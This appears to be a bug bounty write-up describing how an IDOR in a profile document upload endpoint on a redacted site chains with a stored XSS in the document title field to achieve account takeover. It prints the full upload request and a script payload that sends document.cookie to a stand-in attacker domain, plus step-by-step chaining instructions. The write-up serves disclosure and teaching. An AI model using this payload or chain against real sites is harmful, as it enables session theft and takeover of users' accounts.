---
title: "Chaining an IDOR with a Stored XSS for Full Account Takeover"
date: 2026-12-23
categories: [Bug Bounty, Web]
tags: [idor, stored-xss, file-upload, account-takeover, session-hijacking]
description: How an IDOR in a profile file upload endpoint, combined with a stored XSS in the document title field, chained into full account takeover on any user.
---

I identified a vulnerability on a website that allows an attacker to upload arbitrary files to any user's account by manipulating a file parameter that corresponds to a user ID. On its own, this is an IDOR (Insecure Direct Object Reference), but I found it could be chained with a stored XSS vulnerability in the same feature to achieve full account takeover.

Let's call this company `redacted.com`.

## Bug 1: IDOR in Profile Document Upload

The `file` parameter on the profile upload endpoint corresponds to a user ID. By changing this value to an arbitrary number, I could upload a file directly to **any user's profile**, not just my own.

Here's what the vulnerable request looked like:

```http
POST /profile_test.php?file=162302 HTTP/1.1
Host: www.redacted.com
Cookie: PHPSESSID=<REDACTED>
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: multipart/form-data; boundary=----geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Origin: https://www.redacted.com
Referer: https://www.redacted.com/profile_test.php?file=162302

------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="authenticity_token"

<REDACTED>
------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="form_name"

profile_documents
------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="doc_title"

file name
------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="doc_type"

CV
------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="file"; filename="sample.pdf"
Content-Type: application/pdf

bytes data here

------geckoformboundarye0240ccaeb97cb133cd3d50f43716172
Content-Disposition: form-data; name="commit"

Upload
------geckoformboundarye0240ccaeb97cb133cd3d50f43716172--
```

The `file=162302` parameter is the only thing standing between uploading to my own profile and uploading to anyone else's. Change the number, and the upload lands on a completely different account.

## Bug 2: Stored XSS via the Document Title

On its own, an arbitrary file upload to another user's profile is already a serious bug. But I kept looking at how the uploaded document actually gets rendered, and that's where it got worse.

When a file is uploaded, the application builds an HTML table to display the document title. The `doc_title` parameter is **not sanitized**, which means I could inject arbitrary HTML and JavaScript through it.

### Breaking out of the table cell

The `doc_title` value is rendered directly inside a `<td>` element. By injecting a closing `</td>` tag as part of the title, I could break out of the table cell context and inject arbitrary HTML/JavaScript as a sibling of that cell.

**Normal rendering**, with no payload:

```html
<td>
    <a href="javascript:void()"><i class="fa fa-file-pdf-o"></i> &nbsp;file name</a>
    <br>
    <span class="small">Document Type: CV</span>
</td>
```

**Payload**, injected via `doc_title`:

```html
</td><script>fetch(`https://attacker-controlled-domain.example/collect?c=${document.cookie}`)</script>
```

**Resulting rendering**, with the payload injected:

```html
<td>
    <a href="javascript:void()"><i class="fa fa-file-pdf-o"></i> &nbsp;</a></td>
    <script>fetch(`https://attacker-controlled-domain.example/collect?c=${document.cookie}`)</script>
<td class="text-center">
    <a href="profile_test.php?file=162313" class="btn btn-danger btn-xs whitetext">
        <span class="fas fa-solid fa-trash"></span>
    </a>
</td>
```

The injected `</td>` closes the table cell prematurely, and the `<script>` tag gets parsed and executed by the browser completely outside the original cell context.

Because the application doesn't set the `HttpOnly` flag on session cookies, that script can read `document.cookie` directly, which means the session token can be exfiltrated to an attacker-controlled server.

Here's the full table with the payload rendered inside it, alongside a legitimately uploaded document for comparison:

```html
<table class="table table-striped custab">
    <thead>
        <tr class="hidden">
            <th>File</th>
            <th class="text-center"></th>
        </tr>
    </thead>
    <tbody>
        <tr>
            <td>
                <a href="javascript:void()"><i class="fa fa-file-pdf-o"></i> &nbsp;</a></td>
                <script>fetch(`https://attacker-controlled-domain.example/collect?c=${document.cookie}`)</script>
            <td class="text-center">
                <a href="profile_test.php?file=162313" class="btn btn-danger btn-xs whitetext">
                    <span class="fas fa-solid fa-trash"></span>
                </a>
            </td>
        </tr>
        <tr>
            <td>
                <a href="javascript:void()"><i class="fa fa-file-pdf-o"></i> &nbsp;file name</a>
                <br>
                <span class="small">Document Type: CV</span>
            </td>
            <td class="text-center">
                <a href="profile_test.php?file=162314" class="btn btn-danger btn-xs whitetext">
                    <span class="fas fa-solid fa-trash"></span>
                </a>
            </td>
        </tr>
    </tbody>
</table>
```

## Chaining Both Bugs

Individually, the IDOR lets me upload to someone else's profile, and the stored XSS lets me inject a script through an unsanitized field. Put together, they chain into something much worse:

1. Use the **IDOR** to upload a malicious document directly to a victim's profile, with a `doc_title` containing the XSS payload, by simply changing the `file` parameter to their user ID.
2. The payload sits there as a **stored** XSS — no further interaction from the attacker is needed.
3. As soon as the victim opens their own profile page to view their documents, the injected `<script>` tag executes in their browser session.
4. Since session cookies aren't `HttpOnly`, the script can read `document.cookie` and send it to an attacker-controlled endpoint.
5. With the victim's session cookie in hand, the attacker can hijack their session and achieve **full account takeover** — all without the victim ever clicking a link or doing anything other than viewing their own profile.

## Impact

Combined, these two vulnerabilities let an attacker:

- Upload a malicious document to any user's profile via the IDOR.
- Inject JavaScript that executes whenever the victim simply views their own profile.
- Steal the victim's session cookie, since `HttpOnly` isn't set.
- Achieve full account takeover, on any user, with no interaction required beyond the victim logging in and viewing their profile as normal.
